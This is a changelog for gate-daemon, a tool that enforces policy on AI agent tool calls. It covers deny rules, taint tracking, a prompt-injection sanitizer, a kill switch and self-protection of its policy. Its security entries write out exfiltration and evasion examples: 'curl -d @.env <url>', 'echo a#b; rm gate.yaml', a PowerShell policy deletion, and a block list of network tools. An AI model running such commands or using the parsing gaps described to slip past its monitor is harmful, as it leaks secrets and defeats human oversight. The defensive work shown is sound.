# Changelog

All notable changes to `gate-daemon` are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and this project
adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.3.5] - 2026-12-31

### Security

- **One command could upload a secret file:** `curl -d @.env <url>` passed Wave 1 when the user had typed the URL and nothing secret had been read before. The new `gate:default` rule `gate.no-secret-file-egress` denies shell network commands (`curl`, `wget`, `nc`, `scp`, ...) that name a `SECRET` file, whether by its path (`.env`, `*.pem`, SSH keys, ...) or by a label it got in the session. Every policy that extends `gate:default` or `gate:strict` gets it with the update.
- **Targets inside upload syntax and substitutions:** Wave 1 now sees the file in `@path`, `key=@path`, `key=<path`, `key@path`, `-d@path` and `-Tpath`, and the words inside `$(...)` and backticks, also in double quotes. This applies to all target rules and to self-protection.

### Changed

- The new rule also denies network commands that only use a secret file locally, such as `curl --cacert ca.pem`, `scp -i key.pem` or `source .env && curl ...`. Run these yourself.
- `http://` and `https://` URLs no longer count as secret files by name, so `curl -O https://host/ca.pem` still works.
- `gate init` writes `policy_version: "0.3.5"`, and `SKILL.md` links the `v0.3.5` docs.

## [0.3.4] - 2026-12-30

### Added

- **Unified, metadata-only OpenTelemetry signals:** next to the existing `gate.decision` spans, the daemon can export six low-cardinality metrics (`gate.daemon.up`, `gate.decisions.total`, `gate.decision.duration`, `gate.sessions.active|tainted|frozen`) and one decision log record per `audit.jsonl` line, whose `entry_digest` is an external checkpoint for the local hash chain. Logging works across the OpenTelemetry SDK versions the package supports. Resource attributes add `service.instance.id`, `gate.mode`, `gate.lockdown` and `gate.policy_sha256`. No verdict or rule changes, and any telemetry or SDK failure is a warning, never an outage.
- **`gate telemetry init | enable | status | disable`:** points the daemon at a local viewer (Grafana LGTM with the bundled `gate-fleet.json` dashboard, .NET Aspire, `otel-tui`, `otel-desktop-viewer`) or any OTLP/HTTP endpoint through `<config_dir>/telemetry.json`, without touching the locked policy. Standard `OTEL_*` variables take precedence. Auth header values stay in the environment or the OS keyring, bound to their endpoint. `gate telemetry status` repeats the viewer's URL and its start and stop commands.
- **`gate setup`:** a guided first setup and a menu for later changes (shadow or enforce, Blind Critic, signed audit, telemetry, agent skills, hooks). Choices can be answered by number, name or Tab. It previews every change, starts the daemon before it installs the fail-closed hooks, and prints one secret-free command that repeats the setup.
- **Read-only modes for coding agents:** `gate setup --inspect --json` reports the state and its issues, and `gate setup --dry-run --json` the planned changes and the command for them, both without secret values. In a Claude Code or Gemini CLI shell, `gate setup` refuses to change anything (exit `2`).
- **Global agent skill install:** `gate setup --skill detected` installs `SKILL.md` with its reference guides for the agents found in your home directory. `python -m gate.skill_pack` packs the same folder as a reproducible zip for upload.
- **Audited kill switch:** `gate stop --all | --session ID`, `gate resume` and `gate session unfreeze` let a human halt agents while the daemon keeps enforcing. Stopped calls return `ESCALATE` (`builtin:human-stop`) on every transport, also in shadow mode and for calls already being evaluated. Stops survive a restart (`<config_dir>/run/halt.json`), and each action leaves a chained (and, with signing on, signed) audit receipt and an OpenTelemetry security record. `gate session unfreeze` also lifts Loop Breaker freezes.
- **Local admin boundary:** the `/admin` routes need a per-boot token in `<config_dir>/run/admin.token` (mode `0600`). `builtin:self-protect` now denies agents that directory and the control commands for every tool, reads included, whatever `self_protect` says.
- **Stale-config warning:** `gate status` and `gate check` say when `gate.yaml` or `telemetry.json` changed after the running daemon started, and which command applies it, also for the OS service. `gate status` now reports an OS service or foreground daemon as running, and `gate reload` restarts the service.
- **Cursor, OpenAI Codex CLI and Google Antigravity:** `gate init --client cursor|codex|antigravity` merges GATE into the agent's own hook file (`gemini` works too), and the dependency-free `gate hook --client ...` passes each event to the daemon and denies the tool call if it gets no answer. Tool names are translated, so one policy covers all agents; a Codex patch is checked file by file. `ASK` denies. Session ids get the agent's name as prefix. Codex 0.180.0 was tested live, Cursor and Antigravity against their published formats only.
- **Guides:** `docs/HOWTO.md` (twelve tested recipes and a table of all optional features with their defaults and switches) and `docs/FAQ.md`.
- **`features:` line** in the text output of `gate status` and `gate setup --inspect`: which optional policy features are on. The JSON output is unchanged.
- **`gate verify-audit --chain-only`** checks the hash chain of an unsigned log. Without it, unsigned lines still fail.
- **Optional `system:` policy block** (`id`, `role`, `risk_tier`, `owner`): descriptive metadata copied to audit receipts and resource attributes.

### Changed

- Every command and option now has a short, plain `--help` text, and commands end with copy-pasteable examples.
- **`gate init --template mcp-gateway`:** `mcp-destructive-ask` now also matches bare tool names (`delete_user`, `deleteUser`), and the file explains when to use `require_origin` and when an allowlist, with a disabled allowlist rule. Existing policies are not changed.
- `gate config --help`, `gate setup` and the docs now say that the provider is shared by all optional LLM features, not only the Blind Critic, and which `model` setting wins.
- `builtin:self-protect` also covers `.cursor/hooks.json`, `.codex/hooks.json`, `.codex/config.toml`, `.agents/hooks.json` and `~/.gemini/config/hooks.json`.
- The agentgateway recipe pins agentgateway `v1.8.1` instead of `latest`, and `host.docker.internal` now also resolves on Linux.
- `gate-daemon` claims its port before it starts the app; on a busy port it exits `1` with a one-line message.
- With OpenTelemetry on and `OTEL_EXPORTER_OTLP_ENDPOINT` set, metrics and decision logs are now exported there as well as spans. Set `OTEL_METRICS_EXPORTER=none` and `OTEL_LOGS_EXPORTER=none` to keep spans only.
- `SKILL.md` reads its guides from `./references/` when they are there.
- A top-level `system:` key in `gate.yaml`, previously ignored, is now validated.
- `gate init` writes `policy_version: "0.3.4"`, and `SKILL.md` links the `v0.3.4` `SPEC.md`. The demo and AgentDojo starter policies still declare `0.3.1`.

### Fixed

- **The agentgateway recipe enforced almost nothing:** it used the `mcp-gateway` template, whose rules matched only `mcp__...` names, while agentgateway sends bare names such as `send_email`. The recipe now ships its own `policy/gate.yaml`, which checks both kinds of names on the arguments alone: a recipient allowlist, a URL allowlist, an amount ceiling and a block on destructive tools. **If you deployed the earlier recipe, switch to this policy.** gate-daemon still sees neither prompts nor tool results behind a gateway.
- **`gate audit enable` dropped comments:** only the comments at the top of `gate.yaml` survived. Edits now keep every comment and the formatting (`gate.policy_edit`, also used by `gate setup`), and a policy that cannot be edited without side effects, such as `audit: {sign: false}` on one line, is refused.

### Security

- **Shell comment parsing in Wave 1:** a `#` inside a word, as in `echo a#b; rm gate.yaml`, hid the rest of the line from self-protection and from every rule, tagger and exclusion that matches paths in shell commands. Now only a `#` that a shell would treat as a comment is skipped, up to the end of its line. A path split by a backslash-newline is matched too. `cmd_regex` rules always saw the full command.

## [0.3.3] - 2026-12-30

### Added

- **Opt-in two-view `ASK` resolver (`ask_resolver:` in `gate.yaml`, off by default):** a prompt-aware reviewer, separate from the Blind Critic, that can settle a composed Wave 1 `ASK`. A routing view (the clean prompt plus only the call's targets and embedded URLs / emails) and a payload view (the clean prompt plus truncated arguments) must both answer `ALLOW` to allow. Either `DENY` denies and counts toward the Loop Breaker; any disagreement, timeout or malformed reply keeps the `ASK`.
  - It never runs on `ALLOW`, `DENY` or a frozen session, and never sees tool output or the conversation.
  - It is skipped for sessions without a clean bootstrap prompt, sessions holding `SECRET` / `PII` (or any configured `confidential_labels`), rules with the new `require_human: true`, and probe `ASK`s.
  - Only the locked policy can enable it; no environment variable does. The clean prompt is kept only while it (or the output sanitizer) is enabled, never reaches the Blind Critic, and never appears in `audit.jsonl`, logs, reasons or spans.
  - Both views count a target as referenced when it visibly resolves a person, organization, site or path the user named. They accept an internal target the user asked to find, select or iterate over by a runtime condition, and standard intermediate steps on the requested target (cloning a requested repository, creating a subdirectory inside a requested path, adding a requested item to the cart). Unnamed parties, mismatched domains, ungrounded external targets and unrequested embedded URLs or emails stay `DENY`.
  - Audit lines gain an opaque `ask_resolver` outcome record, and a resolver `DENY` reason names both views' decisions (`routing=ALLOW payload=DENY`), never prompt or argument text. `GATE_ASK_RESOLVER_MOCK` replaces both views in tests.
- **Opt-in, prompt-anchored `post_action` output sanitizer (`output_sanitizer:` in `gate.yaml`, off by default):** reviews untrusted tool output (tagged `UNTRUSTED_INGEST`) before the agent sees it and strips prompt-injection spans.
  - The default `llm_strip` backend is a clean-room detector in the style of PromptArmor (Shi et al., arXiv:2507.15219). It wraps the output in per-call random-nonce tags and treats meta-injections as injections. It receives the session's clean prompt in a separate `<user_request_{nonce}>` block, so task items the user asked the agent to carry out are kept. `http` and `command` (argv only, never a shell) plugins are also available.
  - Reported spans are matched against the original output and their merged union is removed once, so overlapping, nested or duplicate spans strip cleanly. A blank or missing span keeps the raw output.
  - On any timeout, error, malformed reply or oversized output it keeps the raw output untrusted. It never clears taint labels, skips remote backends for `SECRET` / `PII` sessions and never runs in lockdown.
  - A reviewed read's values, and web links embedded in the reviewed text, get the new **`sanitized`** origin tier. It ranks above `user_named_source` and below `trusted_read`, and is implied wherever `require_origin.allowed` lists `user_named_source`.
  - The Claude Code `PostToolUse` route returns `hookSpecificOutput.updatedToolOutput` only when the output changed. `GATE_SANITIZER_MOCK` replaces the backend in tests.
- **`url_has_exfil_shape(value)` CEL helper:** a pure, DNS-free check that separates benign read-only URLs from exfiltration / SSRF shapes (query or fragment payloads, encoded path segments, embedded credentials, private / loopback / metadata hosts), failing closed on malformed input.
- **Architect reliability:** a reply with an unknown tool, invalid CEL or malformed JSON gets `architect.max_repair_retries` (default `1`) corrective retries, each carrying only a fixed error message, never the rejected reply. A further failure still raises `ContractDraftError`. `openai` and `gemini` requests also constrain `allowed_tools` with a JSON-schema `enum` of the offered tools.
- **Loop Breaker `loop_breaker.max_repeated_denials` (default off):** freezes a session after N denials of the same `(tool, rule)` over the whole session (an `ALLOW` does not reset it), alongside the unchanged consecutive `max_denials`.
- **AgentDojo harness:**
  - opt-in `wave1_resolver`, `full_contract_resolver`, `wave1_sanitizer` and `wave1_sanitizer_resolver` modes, with resolver and sanitizer counts in run files and reports;
  - the AgentDyn suites `github`, `shopping` and `dailylife` (when named with `--suites`), with blind starter policies and a deterministic strided split: task `i` in numeric order is Dev when `i % 4 == 0`, so both slices span the task list without anyone reading prompts. The four AgentDojo suites keep their contiguous split;
  - an `All suites (weighted)` report row, micro-averaged by true counts;
  - bare OpenAI model names (`gpt-*`, `o1*`, `o3*`, `o4*`) run directly on `OPENAI_API_KEY` when no `OPENROUTER_API_KEY` is set;
  - `freeze` also hashes `src/gate/ask_resolver.py`, `src/gate/urls.py` and `src/gate/sanitizer.py`.
- **Docs:** a "Verifying Releases & SBOM" section in `SECURITY.md`, and an "Install the Agent Skill" section in `docs/CLI.md`.

### Changed

- **`slack` starter policy:** the four hard-`DENY` untrusted-origin rules are removed. A target that only untrusted output supplied is now an `ASK` from the existing `require_origin` rules, so `--ask-mode deny` still blocks it and the resolver may review it. Message reads are also tagged `UNTRUSTED_INGEST` (`triggers_critic: false`, so Wave 2 routing is unchanged), and `get_webpage` may fetch a non-exfil URL of `sanitized` origin.
- **Starter policies: Wave 1 floor on every mutating tool.** After an outside read, every state-changing tool in `travel`, `github`, `shopping` and `dailylife` gets a deterministic, resolver-eligible `ASK`, including file and directory writes, repository and cart changes, calendar events and reservations.
- **AgentDyn policies gate browsing:** `github-url-origin`, `shopping-url-origin` and `dailylife-url-origin` also match `browse_webpage`. After an outside, internal or personal read, visiting a URL the user never named gives an `ASK`. The exfil-URL rules stay `require_human` and are listed first, so they are the rule reported.
- **`SKILL.md`** opens with the "Agent Workflow Rule", stating that the Markdown only steers the agent and that `builtin:self-protect` and `.gate.lock` enforce it. It links the `v0.3.3` `SPEC.md`.
- `gate init` writes `policy_version: "0.3.3"`. The demo and AgentDojo starter policies still declare `0.3.1`.

### Fixed

- **The v0.3.1 `slack` utility cliff:** indirect references (*"the channel starting with X"* → `X_0`) and benign `get_webpage` lookups no longer hard-fail. Untrusted-origin targets now `ASK` instead of `DENY`, which the opt-in resolver can settle against the clean prompt.
- **Avoidable Architect `contract_failures`** from tool-name typos, now repaired by the bounded retry and the tool-name `enum`.

### Security

- **`ask_resolver` trust boundary** (`SECURITY.md`, `docs/POLICY.md`): the resolver assumes a trusted initial prompt typed by a human, and must stay `enabled: false` where tickets, issues, webhooks or end-user chat can fill that prompt slot.
- **The output sanitizer is defense in depth;** the deterministic rules stay the hard floor. Its audit lines record only `outcome`, `backend`, `modified` and `spans_removed`. A rejected reply is logged as `ValueError` plus a fixed reason token (`json_decode`, `schema_mismatch`, `too_many_spans`, `flag_mismatch`, `span_not_found`), never output, span or prompt text.
- **Exfil-shaped URLs need a human:** in the `slack` and AgentDyn starter policies, an exfil-shaped URL the user never named, fetched or posted after internal or outside content, is a `require_human` `ASK` that the resolver never settles.
- **No mutating tool relies on the output sanitizer alone,** and visit-link / click-fraud / SSRF injections through `browse_webpage` pause at Wave 1 in the AgentDyn policies.

## [0.3.2] - 2026-12-21

### Added

- **`gate audit pubkey [--policy PATH] [--key-file PATH]`:** prints the Ed25519 audit verification key, byte-identical to the `audit-signing.pub` that `gate audit-keygen` writes. It uses a matching sibling `.pub`, or derives the key in memory from `audit.key_file`, `$<audit.key_env>` or the OS keyring. It never prints private key material or the audit HMAC key, and exits `1` cleanly when signing is off or no key loads. `pubkey` is now a reserved word after `gate audit`, like `enable`: write `gate audit ./pubkey` for a log file of that name.
- **Grouped `gate --help`:** every command in four groups (Start, Daemon, Policy & Audit, Inspect) plus a 2-line quickstart. No command or flag was renamed.
- **Docs inside the wheel:** `docs/CLI.md`, `docs/POLICY.md`, `docs/INTEGRATIONS.md` and the new agent skill ship under `gate/_bundled/`; `gate.bundled_docs.bundled_path(name)` finds them (falling back to the checkout for editable installs).
- **Cross-agent skill `skills/gate-daemon/SKILL.md`:** opens with an Agent Workflow Rule, enforced by the daemon's `builtin:self-protect` and `.gate.lock` rather than by the Markdown (inspect, explain, dry-run and draft; never edit, unlock or re-lock `gate.yaml`, edit `.claude/settings.json`, or run `gate down`) and routes to the bundled docs and the tag-pinned `SPEC.md`.
- **Operating-systems guide** in `docs/INTEGRATIONS.md`: Linux, macOS, native Windows and WSL2, with installation steps for the agent skill.

### Changed

- `gate up` / `gate down` accept `--platform windows`. On native Windows, `--install-service` / `--uninstall-service` exit `1` before reading the policy, write nothing, and point to `gate up` or WSL2 with `systemd --user`.
- `gate lock` and `gate check` print OS-accurate read-only hints: `chmod 444` on POSIX, and `attrib +R` with an NTFS ACL (`icacls`) note on Windows.
- `pyproject.toml` declares `Operating System :: Microsoft :: Windows`. `cryptography` stays a base dependency; the `[audit-sign]` extra is kept for compatibility.
- `gate init` writes `policy_version: "0.3.2"`. The demo and AgentDojo starter policies are unchanged and still declare `0.3.1`.

### Fixed

- **Windows paths in Wave 1:** `\` separators are normalized before matching, so `builtin:self-protect`, rule target globs, taggers and taint inheritance treat `C:\repo\gate.yaml` like `C:/repo/gate.yaml`. Unquoted backslash paths in PowerShell commands (`Remove-Item C:\repo\gate.yaml`) are matched too. Exclusions stay strict: only literal path values on Windows are converted, `..` is never excluded, and a `\` in a shell word still blocks exclusion.
- **Atomic writes over read-only files on Windows** (`gate lock`, `gate restore`, `gate audit enable`, snapshots): the destination's read-only bit is cleared only for one retry of the atomic replace, the intended mode is applied, and a file held open by another process is left untouched with a clear error.
- **`gate up --install-service` on Linux:** a policy directory containing a space, `%`, `"` or `\` now produces a systemd unit that systemd accepts. `WorkingDirectory=` is no longer quoted (quoting made it "not absolute"), `%` is escaped as `%%`, and `ExecStart=` / `Environment=` use systemd's double-quote escaping instead of POSIX shell quoting.
- **`gate up` / `down` / `status` / `reload` on Windows:** the background daemon is detached with Windows creation flags, liveness is checked with `OpenProcess` / `GetExitCodeProcess` (on Windows `os.kill(pid, 0)` would terminate the process), and stopping never uses `SIGKILL` and tolerates processes that already exited.

## [0.3.1] - 2026-12-19

### Added

- **Zero-key Wave 1 default:** `security_unit.critic_enabled` (default `false` in `gate:default`). The Blind Critic is opt-in through the policy or the additive `GATE_CRITIC_ENABLED=1`; `security_unit.critic_tools` routes calls when Wave 2 is on.
- **Live prompt admission:** a fail-open Claude Code `UserPromptSubmit` hook (`/hook/claude/user-prompt`) admits each turn's prompt values.
- **Declarative parameter-origin rules:** `require_origin: {params, allowed, extract: value | targets | urls}` over the `prompt`, `trusted_read`, `user_named_source` tiers. `extract: urls` checks the web links (scheme URLs, `www.` links, and bare domains ending in `.com`, `.net`, `.org`, `.info`, `.biz`, `.edu`, `.gov` or `.example`) inside free text such as a message `body`, at evaluation time only. Other TLDs, defanged links and obfuscated text are not covered.
- **Explain → Shadow → Enforce:**
  - `gate explain` (offline dry run) and `gate policy show`;
  - operator-only shadow mode (`--shadow` / `GATE_SHADOW_MODE`; never in `gate.yaml`);
  - `gate audit` summaries with `--shadow-report`.
- **Live metadata-only provenance trace** (`/trace/recent`, `/trace/stream`, `gate trace`).
- **Service lifecycle:**
  - `gate up` / `down` / `status` / `reload`;
  - `gate up --install-service` (systemd user unit or launchd agent);
  - `gate lock` snapshots and `gate restore`.
- **Onboarding:**
  - non-destructive `gate init` that merges `.claude/settings.json`;
  - `--template coding | coding-strict | mcp-gateway`, `--hooks-only` and `--signed`;
  - `gate audit enable` for one-command signed audit.
- **`gate demo [--json]`:** an offline, zero-key demonstration with real signed and verified audit.
- **Packaging:**
  - a `gate-daemon` console script next to `gate`;
  - the `otel-otlp` extra (OTLP span export via `OTEL_EXPORTER_OTLP_*`);
  - a Claude Code plugin manifest (`.claude-plugin/plugin.json`);
  - project URLs and classifiers.
- **Docs:** `docs/CLI.md`, `docs/POLICY.md`, `docs/INTEGRATIONS.md`, and the `recipes/agentgateway/docker-compose.yml` stack.

### Changed

- `gate init` writes `policy_version: "0.3.1"`.
- **Gate 1:** `security_unit.read_only_tools` are exempt from a contract's `allowed_tools`.
- `cryptography>=42` is a base dependency (it was in the `audit-sign` extra).
- **Coding demo:**
  - `demos/coding-agent/` runs zero-key;
  - the `coding` template allows `Bash` egress only to targets of `prompt` or `trusted_read` origin.
- **AgentDojo benchmark:**
  - all four starter policies declare `policy_version: "0.3.1"` and route egress by parameter origin (`require_origin`);
  - `slack` checks each URL, direct-message recipient, channel, membership change and body link instead of tainting the whole session after a channel read, and its directory lookups never admit identities;
  - `workspace` and `travel` ask before emailing a link the user never named after reading outside content;
  - `full_gate` explicitly enables the Blind Critic, `wave1_only` disables it, and `full_contract` follows the policy default (contract + Wave 1 unless enabled);
  - the v0.2.3 results do not cover these policies.

### Security

- **Environment can only add protection:** `GATE_CRITIC_ENABLED=0` never disables a policy's `critic_enabled: true`. A `shadow` key in `gate.yaml` is rejected, so a policy edit cannot downgrade enforcement.
- **Fail-closed policy recovery:** `gate restore` writes only a snapshot whose SHA-256 matches the expected lock digest.
- **Service units and run state hold no secrets.** The only CLI path that prints a secret is the documented headless `export GATE_AUDIT_HMAC_KEY=…` line of `gate audit enable`.
- **URL identity keys:** `https://<host>[/]` and a bare `<host>[/]` are the same identity, so a typed `www.a.example` vouches for `https://www.a.example/`. `http://`, added paths or queries and other subdomains never match (no downgrade, no path loosening).
- **No vouching by naming:** a recipient, member or link found in a page or file the user named (`user_named_source`) no longer passes the `mcp-gateway` template's `mcp-recipient-origin` or the `slack` benchmark policy. Naming a source vouches for the source, not for what is written inside it.
- **Metadata only:** the trace, `gate explain`, `gate policy show` and audit summaries never carry raw prompts, payload values, probe header secrets or raw session ids. Session ids are HMAC-keyed.
- **Shadow mode logs the true decision:** the audit, telemetry and trace record the true verdict, with a `shadow` flag.

## [0.3.0] - 2026-12-15

### Added

- **Per-tool `max_calls`** in `SecurityContract` (rule `contract:max-calls`), counted on final `ALLOW` verdicts per session.
- **Configurable Architect resilience:** an optional `architect:` block (`max_retries`, `retry_backoff_ms`, `timeout_s`, `on_failure: deny | policy_only`).
- **Multi-transport PIP probes:** `subprocess`, in-process `plugin` (entry-point group `gate.probes`) and read-only `http` probes behind one cached, timeout-bounded interface, plus `expr`-gated probes that run only when their CEL condition holds.
- **Gateway and agent interop:**
  - AuthZEN 1.0 Obligations for `ASK` / `ESCALATE` and COAZ-MCP request shapes on `/access/v1/evaluation`;
  - `POST /ext-authz` for HTTP external-authorization gateways (MCP lifecycle methods pass unevaluated), with the `recipes/agentgateway/` recipe;
  - `gate init --managed` (Claude Code `managed-settings.json`);
  - Gemini CLI `BeforeTool` / `AfterTool` hooks (`/hook/gemini/before-tool`, `/hook/gemini/after-tool`).
- **Signed audit logs:** optional `audit:` block; with `audit.sign: true` every line is an Ed25519-signed DSSE envelope around an `in-toto` Statement v1. New `gate audit-keygen` and `gate verify-audit` commands. Optional extra `gate-daemon[audit-sign]`.
- **OpenTelemetry decision spans:** optional `telemetry:` block and `gate-daemon[otel]` extra. One metadata-only `gate.decision` span per decision, nested under an incoming W3C `traceparent` on `/ext-authz` and `/access/v1/evaluation`.

### Changed

- **Audit log format (breaking for log consumers):**
  - the subject digest key is now `hmac-sha256` (keyed) instead of `sha256`, and command digests in `target_summary` read `cmd hmac-sha256:…`;
  - every predicate adds `seq` (1-based) and `prev_digest` (`null`, then `sha256:<hex>` of the previous line), forming a hash chain;
  - `predicateType` is now `https://gate-framework.org/attestations/decision/v1`.
- The audit HMAC key comes from `GATE_AUDIT_HMAC_KEY`, then the OS keyring, then an ephemeral per-process key (digests then differ across restarts).
- Nested `url` / `uri` fields in critic payloads are reduced to `scheme://host` (previously only top-level `url` was sanitized).
- `gate init` writes `policy_version: "0.3.0"`.

### Security

- **Tamper-evident audit:** `gate verify-audit` reports every tampered, unsigned, foreign-key, deleted, reordered or spliced line. Truncation strictly from the tail still needs an external checkpoint.
- **Fail-closed signing bind:** with `audit.sign: true`, the daemon refuses to start if `cryptography` is missing or the signing key is absent or invalid. Keys are never logged or written.
- **Policy-Lock lockdown trust boundary:** a hash-mismatched `gate.yaml` is never parsed, not even for `audit:` / `telemetry:`. In lockdown, signing and spans come only from `GATE_AUDIT_SIGN` / `GATE_OTEL_ENABLED`.
- **SSRF guard on HTTP probes** (checked on the literal URL host when the policy loads; no DNS resolution): link-local, unspecified, cloud-metadata and ambiguous numeric hosts are always refused; loopback needs `allow_loopback: true`; URLs must be fixed (no templates) and carry no credentials. Probe headers and payload or result content are never logged.
- **Metadata-only spans:** no payload values, URLs, commands, reasons, label descriptions, raw session ids or keys. Tracer failures never change a verdict.
- **Fail-closed transports:** malformed AuthZEN / `ext-authz` requests are denied unevaluated, and Gemini CLI `BeforeTool` denies when the daemon is unreachable.

## [0.2.3] - 2026-12-15

### Added

- **CEL `expr` conditions** on rules and dynamic taggers (typed thresholds and string checks over tool arguments), compiled when the policy loads.
- **Security Architect + Gate 1 contracts:** optional full contract mode. The Architect drafts a typed `SecurityContract` from the clean prompt, and Gate 1 freezes it before the first tool call. Optional `tool_schemas` are rendered as description-stripped signatures.
- **Egress floor (`admitted()`)** via `identity_admission`, and the **Session Provenance DAG**: `arg_origin()` with five origin tiers, multi-hop `INDIRECT_SOURCE`, and a metadata-only Wave 2 `arg_lineage`.
- **Policy-driven Wave 2 routing:** `security_unit.read_only_tools` (merged through `extends`) and label-level `triggers_critic`.
- **Transient-error retry:** HTTP `429`/`503` replies from the critic and Architect providers are retried twice with short backoff.
- **AgentDojo benchmark harness** (`benchmarks/agentdojo/`): a `GateToolsExecutor` adapter, four blind starter policies, a 25% Dev / 75% Held-Out task split, `calibrate` → `freeze` → `final` phases, and a self-contained HTML/Markdown report.

### Security

- **Fail closed everywhere new:**
  - CEL evaluation errors and type confusion (e.g. `"amount": "999"`);
  - Architect drafting errors (no wildcard fallback);
  - critic retries that are exhausted.
- **Strictly narrowing contracts:** a Security Contract can only narrow `gate.yaml`, and freezes one way. It never reaches the Blind Security Critic.
- **No plaintext identities:** identity values are stored only as keyed HMAC-SHA256 digests. `admitted()` and `arg_origin()` never raise, so the CEL logger cannot leak payload values.
- **Untrusted-origin targets denied:** egress targets that only untrusted content produced are `DENY` in the starter policies. Poisoned lookups never admit identities.
- **Copy-on-write identity index:** it is safe to read concurrently with `PostToolUse` recording.
- **Untrusted text is neutralized:**
  - tool descriptions are stripped before they reach the Architect;
  - benchmark failure traces are HTML-escaped in reports;
  - logged contract-draft errors are scrubbed of prompt tokens and keys.

## [0.2.2] - 2026-11-29

Initial public release under the Apache License 2.0.

### Added

- **Two-wave policy decision point** for AI agent tool calls. Wave 1 is a deterministic `gate.yaml` policy (labels, taggers, `ASK`/`DENY` rules, `exclude_target_glob`, `shell=False` content probes). Wave 2 is a Blind Critic with six provider presets (`claude`, `openai`, `gemini`, `grok`, `ollama`, `custom`).
- **Taint tracking** with session and resource labels. Output probes can taint a session from any source, and directories and shell globs (`notes/`, `.`, `notes/*`) inherit the labels of the files they cover.
- **Built-in presets** `gate:default` and `gate:strict` (`ASK` on non-allowlisted `Bash` once secrets are in play), extended strictly additively via `extends`.
- **Adapters and CLI:** Claude Code `PreToolUse`/`PostToolUse` hooks, OpenID AuthZEN 1.0 (`POST /access/v1/evaluation`), and `gate init | config | lock | check`. Critic API keys are stored in the OS keyring.
- **Observability:** metadata-only, `in-toto`-shaped `audit.jsonl` with `rule_id` and `duration_ms`; daemon logs for every non-`ALLOW` verdict and for critic HTTP errors (numeric status, provider, sanitized summary).
- **Demo** `demos/coding-agent/` ("The Helpful Support Handoff"): an honest support ticket, a SQLite fixture, and a QA-contractor handoff that GATE stops.

### Security

- **Fail closed everywhere:** critic errors, timeouts, malformed replies, probe failures, and a tampered policy (Policy Lock via `.gate.lock` / `GATE_POLICY_SHA256`) all yield `DENY`. Built-in self-protection covers `.claude/`, `gate.yaml`, `.gate.lock` and `src/gate/`. A Loop Breaker freezes sessions after repeated denials.
- **Hardened Blind Critic input:**
  - the critic never sees the conversation and has no tools;
  - Python/shell comments are stripped;
  - **every** quoted string literal is redacted to `[REDACTED_STR len=… entropy=… b64=…]`, lifting only `scheme://host` URL origins;
  - in tainted sessions every non-local-read tool goes to the critic;
  - the agent receives only an opaque `Action blocked by GATE security policy.` on `DENY`.
